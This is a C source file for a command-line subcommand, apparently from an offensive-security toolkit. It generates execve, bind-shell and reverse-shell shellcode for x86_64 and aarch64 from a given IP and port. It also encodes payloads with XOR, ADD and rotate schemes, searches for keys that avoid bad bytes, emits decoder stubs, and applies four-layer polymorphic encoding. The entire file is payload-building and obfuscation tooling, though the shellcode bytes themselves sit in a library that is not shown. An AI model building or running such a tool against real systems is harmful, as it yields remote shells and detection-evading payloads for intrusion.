#include <aio/aio.h>
#include <aio/shellcode.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <getopt.h>
#include <ctype.h>

static void print_usage(const char *prog) {
    fprintf(stderr, "Usage: %s shellcode [options]\n", prog);
    fprintf(stderr, "\nShellcode encoder/decoder/generator\n\n");
    fprintf(stderr, "Modes:\n");
    fprintf(stderr, "  --encode         Encode shellcode (stdin -> stdout)\n");
    fprintf(stderr, "  --decode         Decode shellcode (stdin -> stdout)\n");
    fprintf(stderr, "  --generate       Generate shellcode from template\n");
    fprintf(stderr, "  --decoder-stub   Generate decoder stub\n");
    fprintf(stderr, "  --find-key       Find key that avoids bad bytes\n");
    fprintf(stderr, "  --polymorphic    Polymorphic encode (4 layers)\n");
    fprintf(stderr, "\nEncoder options:\n");
    fprintf(stderr, "  -e, --encoder TYPE    xor, add, rol, ror, poly (default: xor)\n");
    fprintf(stderr, "  -k, --key BYTE        Encoder key (0 = auto-find)\n");
    fprintf(stderr, "  -b, --bad-bytes HEX   Comma-separated bad bytes (e.g., 00,0a,0d)\n");
    fprintf(stderr, "  -i, --input FILE      Input file (default: stdin)\n");
    fprintf(stderr, "  -o, --output FILE     Output file (default: stdout)\n");
    fprintf(stderr, "\nTemplate options:\n");
    fprintf(stderr, "  -t, --template TYPE   execve, bind, reverse (default: execve)\n");
    fprintf(stderr, "  -a, --arch ARCH       x86_64, aarch64 (default: x86_64)\n");
    fprintf(stderr, "  -p, --port PORT       Port for bind/reverse\n");
    fprintf(stderr, "  --ip IP               IP for reverse shell\n");
    fprintf(stderr, "  --cmd CMD             Command for execve (default: /bin/sh)\n");
    fprintf(stderr, "\nDecoder stub options:\n");
    fprintf(stderr, "  -e, --encoder TYPE    Encoder type used\n");
    fprintf(stderr, "  -k, --key BYTE        Key used\n");
    fprintf(stderr, "\n  -h, --help            Show this help\n");
}

static aio_sc_encoder_type_t parse_encoder(const char *s) {
    if (strcmp(s, "xor") == 0) return AIO_SC_ENC_XOR;
    if (strcmp(s, "add") == 0) return AIO_SC_ENC_ADD;
    if (strcmp(s, "rol") == 0) return AIO_SC_ENC_ROL;
    if (strcmp(s, "ror") == 0) return AIO_SC_ENC_ROR;
    if (strcmp(s, "poly") == 0) return AIO_SC_ENC_POLY;
    return (aio_sc_encoder_type_t)-1;
}

static aio_arch_t parse_arch(const char *s) {
    if (strcmp(s, "x86_64") == 0) return AIO_ARCH_X86_64;
    if (strcmp(s, "aarch64") == 0) return AIO_ARCH_AARCH64;
    return AIO_ARCH_UNKNOWN;
}

static aio_sc_template_t parse_template(const char *s) {
    if (strcmp(s, "execve") == 0) return AIO_SC_TEMPLATE_EXECVE;
    if (strcmp(s, "bind") == 0) return AIO_SC_TEMPLATE_BIND;
    if (strcmp(s, "reverse") == 0) return AIO_SC_TEMPLATE_REVERSE;
    return (aio_sc_template_t)-1;
}

static int parse_bad_bytes(const char *s, uint8_t **out_bytes, size_t *out_len) {
    char *copy = strdup(s);
    char *token = strtok(copy, ",");
    size_t count = 0;
    uint8_t *bytes = NULL;
    while (token) {
        uint8_t val = (uint8_t)strtoul(token, NULL, 16);
        uint8_t *new_bytes = realloc(bytes, (count + 1) * sizeof(uint8_t));
        if (!new_bytes) { free(bytes); free(copy); return -1; }
        bytes = new_bytes;
        bytes[count++] = val;
        token = strtok(NULL, ",");
    }
    free(copy);
    *out_bytes = bytes;
    *out_len = count;
    return 0;
}

static int read_stdin(uint8_t **out_data, size_t *out_len) {
    size_t cap = 4096, len = 0;
    uint8_t *buf = malloc(cap);
    if (!buf) return -1;
    int c;
    while ((c = getchar()) != EOF) {
        if (len >= cap) {
            cap *= 2;
            uint8_t *new_buf = realloc(buf, cap);
            if (!new_buf) { free(buf); return -1; }
            buf = new_buf;
        }
        buf[len++] = (uint8_t)c;
    }
    *out_data = buf;
    *out_len = len;
    return 0;
}

static int write_stdout(const uint8_t *data, size_t len) {
    return fwrite(data, 1, len, stdout) == len ? 0 : -1;
}

int cmd_shellcode(int argc, char **argv) {
    static struct option long_opts[] = {
        {"encode",        no_argument,       0, 1},
        {"decode",        no_argument,       0, 2},
        {"generate",      no_argument,       0, 3},
        {"decoder-stub",  no_argument,       0, 4},
        {"find-key",      no_argument,       0, 5},
        {"polymorphic",   no_argument,       0, 6},
        {"encoder",       required_argument, 0, 'e'},
        {"key",           required_argument, 0, 'k'},
        {"bad-bytes",     required_argument, 0, 'b'},
        {"input",         required_argument, 0, 'i'},
        {"output",        required_argument, 0, 'o'},
        {"template",      required_argument, 0, 't'},
        {"arch",          required_argument, 0, 'a'},
        {"port",          required_argument, 0, 'p'},
        {"ip",            required_argument, 0, 1000},
        {"cmd",           required_argument, 0, 1001},
        {"help",          no_argument,       0, 'h'},
        {0, 0, 0, 0}
    };

    int mode = 0;  // 1=encode, 2=decode, 3=generate, 4=decoder-stub, 5=find-key, 6=polymorphic
    aio_sc_encoder_type_t encoder = AIO_SC_ENC_XOR;
    uint8_t key = 0;
    const uint8_t *bad_bytes = NULL;
    size_t bad_bytes_len = 0;
    const char *input_file = NULL, *output_file = NULL;
    aio_sc_template_t template = AIO_SC_TEMPLATE_EXECVE;
    aio_arch_t arch = AIO_ARCH_X86_64;
    uint16_t port = 0;
    const char *ip = NULL;
    const char *cmd_str = "/bin/sh";

    int opt;
    while ((opt = getopt_long(argc, argv, "e:k:b:i:o:t:a:p:h", long_opts, NULL)) != -1) {
        switch (opt) {
            case 1: mode = 1; break;
            case 2: mode = 2; break;
            case 3: mode = 3; break;
            case 4: mode = 4; break;
            case 5: mode = 5; break;
            case 6: mode = 6; break;
            case 'e': encoder = parse_encoder(optarg); break;
            case 'k': key = (uint8_t)strtoul(optarg, NULL, 0); break;
            case 'b': parse_bad_bytes(optarg, (uint8_t **)&bad_bytes, &bad_bytes_len); break;
            case 'i': input_file = optarg; break;
            case 'o': output_file = optarg; break;
            case 't': template = parse_template(optarg); break;
            case 'a': arch = parse_arch(optarg); break;
            case 'p': port = (uint16_t)atoi(optarg); break;
            case 1000: ip = optarg; break;
            case 1001: cmd_str = optarg; break;
            case 'h': print_usage(argv[0]); return 0;
            default: print_usage(argv[0]); return 1;
        }
    }

    if (mode == 0) {
        fprintf(stderr, "Error: Mode required (--encode, --decode, --generate, --decoder-stub, --find-key, --polymorphic)\n");
        return 1;
    }

    uint8_t *data = NULL;
    size_t data_len = 0;
    uint8_t *out_data = NULL;
    size_t out_len = 0;

    if (mode == 3) {  // generate
        aio_sc_template_config_t tcfg = {
            .arch = arch, .type = template, .port = port, .ip = ip, .cmd = cmd_str
        };
        aio_error_t err = aio_sc_template_generate(&tcfg, NULL, &out_len);
        if (err != AIO_OK) { fprintf(stderr, "Error getting size: %s\n", aio_strerror(err)); return 1; }
        out_data = malloc(out_len);
        err = aio_sc_template_generate(&tcfg, out_data, &out_len);
        if (err != AIO_OK) { fprintf(stderr, "Error: %s\n", aio_strerror(err)); free(out_data); return 1; }
    }
    else if (mode == 4) {  // decoder-stub
        aio_error_t err = aio_sc_decoder_stub(arch, encoder, key, NULL, &out_len);
        if (err != AIO_OK) { fprintf(stderr, "Error getting size: %s\n", aio_strerror(err)); return 1; }
        out_data = malloc(out_len);
        err = aio_sc_decoder_stub(arch, encoder, key, out_data, &out_len);
        if (err != AIO_OK) { fprintf(stderr, "Error: %s\n", aio_strerror(err)); free(out_data); return 1; }
    }
    else {
        if (input_file) {
            FILE *f = fopen(input_file, "rb");
            if (!f) { fprintf(stderr, "Cannot open input: %s\n", input_file); return 1; }
            fseek(f, 0, SEEK_END);
            data_len = ftell(f);
            fseek(f, 0, SEEK_SET);
            data = malloc(data_len);
            fread(data, 1, data_len, f);
            fclose(f);
        } else {
            if (read_stdin(&data, &data_len) != 0) { fprintf(stderr, "Error reading stdin\n"); return 1; }
        }

        if (mode == 1) {  // encode
            out_data = malloc(data_len);
            memcpy(out_data, data, data_len);
            out_len = data_len;
            aio_sc_encoder_ctx_t ctx = { .data = out_data, .len = data_len, .key = key, .type = encoder,
                                          .bad_bytes = bad_bytes, .bad_bytes_len = bad_bytes_len };
            if (key == 0) {
                aio_error_t err = aio_sc_find_key(data, data_len, encoder, bad_bytes, bad_bytes_len, &ctx.key);
                if (err != AIO_OK) { fprintf(stderr, "No valid key found\n"); free(data); free(out_data); return 1; }
                key = ctx.key;
            }
            aio_error_t err = aio_sc_encode(&ctx);
            if (err != AIO_OK) { fprintf(stderr, "Encode failed: %s\n", aio_strerror(err)); free(data); free(out_data); return 1; }
            fprintf(stderr, "[+] Key: 0x%02x\n", key);
        }
        else if (mode == 2) {  // decode
            out_data = malloc(data_len);
            memcpy(out_data, data, data_len);
            out_len = data_len;
            aio_sc_encoder_ctx_t ctx = { .data = out_data, .len = data_len, .key = key, .type = encoder };
            aio_error_t err = aio_sc_decode(&ctx);
            if (err != AIO_OK) { fprintf(stderr, "Decode failed: %s\n", aio_strerror(err)); free(data); free(out_data); return 1; }
        }
        else if (mode == 5) {  // find-key
            aio_error_t err = aio_sc_find_key(data, data_len, encoder, bad_bytes, bad_bytes_len, &key);
            if (err != AIO_OK) { fprintf(stderr, "No valid key found\n"); free(data); return 1; }
            printf("0x%02x\n", key);
            free(data);
            return 0;
        }
        else if (mode == 6) {  // polymorphic
            out_data = malloc(data_len);
            out_len = data_len;
            aio_error_t err = aio_sc_polymorphic(data, data_len, bad_bytes, bad_bytes_len, out_data, &out_len);
            if (err != AIO_OK) { fprintf(stderr, "Polymorphic encode failed: %s\n", aio_strerror(err)); free(data); free(out_data); return 1; }
        }
        free(data);
    }

    if (output_file) {
        FILE *f = fopen(output_file, "wb");
        if (!f) { fprintf(stderr, "Cannot open output: %s\n", output_file); free(out_data); return 1; }
        fwrite(out_data, 1, out_len, f);
        fclose(f);
    } else {
        write_stdout(out_data, out_len);
    }

    free(out_data);
    return 0;
}